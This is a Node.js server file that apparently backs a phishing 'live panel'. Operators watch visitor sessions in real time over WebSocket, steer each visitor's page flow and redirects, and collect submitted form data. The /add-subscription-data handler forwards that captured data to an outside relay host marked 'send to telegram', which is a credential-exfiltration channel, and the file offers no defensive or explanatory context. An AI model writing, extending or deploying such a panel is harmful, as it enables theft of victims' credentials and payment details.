// server.js
const express = require("express");
const bodyParser = require("body-parser");
const http = require("http");
const WebSocket = require("ws");

const app = express();
const server = http.createServer(app); // shared HTTP server
const wss = new WebSocket.Server({ server });
const PORT = 3000;
const clients = new Map();
var clSession = new Map()

// Middleware to parse JSON
app.use(express.json({ limit: "10mb" }));
app.use(express.urlencoded({ limit: "10mb", extended: true }));
app.use(bodyParser.json());


wss.on("connection", (ws) => {
  const id = generateId();
  clients.set(id, { ws, type: "client", status: 'active', data: '' })
  console.log(`--> ${id}`);

  setTimeout(function(){
    sendToRole('admin', {'clients': getIdsByRole('client')})
  }, 1000)

  ws.on("message", (message) => {
    // console.log("WebSocket message:", message.toString());
    try{
        const data = JSON.parse(message.toString());
        if (data.type === "rAdmin" && data.role) {
        clients.get(id).type = data.role;
        console.log(`${id} -> ${data.role}`);
      }else if(data.type == "addSession"){
        var client = clients.get(id)
        client.session = data.value
        assignSession(id, data.value)
        console.log(`${id} -> ${data.value}`)
      }
    }catch(e){
        console.error("Invalid message:", msg.toString());
    }
  });

  ws.on("close", () => {
    var client = clients.get(id)
    if(client != undefined){
      console.log(`<-- ${client.session} -- ${id}`);
      client.status = "offline"
    }else{
      console.log(`<-- unknown`);
    }
  });
});

// Endpoint to receive heartbeat
app.post("/heartbeat", (req, res) => {
  const data = req.body;
  var stat = getStatus(data.session_id)
    var data2 = ""
    if(stat){
      data2 = clients.get(stat.id).data
    }

    sendToRole('admin', {
        clients: getIdsByRole('client'),
        status: stat,
        type: "heartbeat",
        received: data,
        main_data: data2
    });

    var resp = {
        "success":true,
        "session_id":`${data.session_id}`,
        "current_page":`${data.current_page}`
    }
    res.json(resp)
});

app.post("/flow", (req, res) => {
    var data = req.body
    var stat = getStatus(data.session_id)
    sendToRole('admin', {
        clients: getIdsByRole('client'),
        status: stat,
        type: "flow",
        received: data
    });
    var resp = {
        "success":true,
        "panel_action":null,
        "custom_inputs":[],
        "custom_message":"",
        "final_redirect_url":null,
        "locked":0
    }
    res.json(resp)
})

app.post("/add-subscription-data", (req, res) => {
    var data = req.body
    var stat = getStatus(data.user_session)
    var client = clients.get(stat.id)
    sendToRole('admin', {
        clients: getIdsByRole('client'),
        status: stat,
        type: "asd",
        received: data
    });
    var info = data.data1
    var msg = `${data.user_session}\n${info}` // send to telegram
    send_alrt(msg, 'admin_chs')
    client.data += info + "\n\n"
    var resp = {
        "success":"Data inserted successfully."
    }
    res.json(resp)
})

setInterval(function(){
  sendToRole('admin', {'clients': getIdsByRole('client', 'active')})
}, 1000)

function getStatus(session_id){
    var id = getIdBySession(session_id)
    var client = clients.get(id)
    if(id){
        return {
            "stat": client.status,
            "id": id
        }
    }else{
        return null
    }
}

function assignSession(clientId, sessionValue) {
  for (const [id, client] of clients.entries()) {
    if (id !== clientId && client.session === sessionValue) {
      console.log(`<-- ${id}`);

      // Close their socket
      if (client.ws.readyState === WebSocket.OPEN) {
        client.ws.close(4001, "Session taken by another client");
      }

      // Remove from map
      clients.get(clientId).data = clients.get(id).data
      clients.delete(id);
    }
  }
}

function broadcast(data) {
  const msg = JSON.stringify(data);
  wss.clients.forEach((client) => {
    if (client.readyState === WebSocket.OPEN) {
      client.send(msg);
    }
  });
}

function sendToClient(clientId, data) {
  const client = clients.get(clientId);
  if (client && client.ws.readyState === WebSocket.OPEN) {
    client.ws.send(JSON.stringify(data));
  }
}

function getIdBySession(sessionValue) {
  for (const [id, client] of clients.entries()) {
    if (client.session === sessionValue) {
      return id; // return the first matching id
    }
  }
  return null; // if no match found
}

function getIdsByRole(type, status='all') {
  const entries = Array.from(clients.entries());
  const filtered = entries.filter(([id, client]) => {
    if (status == 'active' && client.status == 'active'){
      return client.type === type;
    }else if(status == 'all'){
      return client.type === type;
    }
  });
  const ids = filtered.map(([id]) => {
    return id;
  });
  return ids;
}


// Send to all clients of a certain role
function sendToRole(type, data) {
  for (const [id, client] of clients) {
    if (client.type === type && client.ws.readyState === WebSocket.OPEN) {
      client.ws.send(JSON.stringify(data));
    }
  }
}

function generateId() {
  return Date.now().toString(36) + Math.random().toString(36).substring(2, 8);
}



async function send_alrt(msg, bot) {
    var url = 'https://tele-messages-server.onrender.com/send-message';
    var frmm = {
        tele: msg,
        bot: bot
    };
    
    var resp = await fetch(url, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json' // Set the content type to application/json
      },
      body: JSON.stringify(frmm)
    })
    // var data = await resp.json()
}

// Start server
server.listen(PORT, () => {
  console.log(`Server running on port: ${PORT}`);
});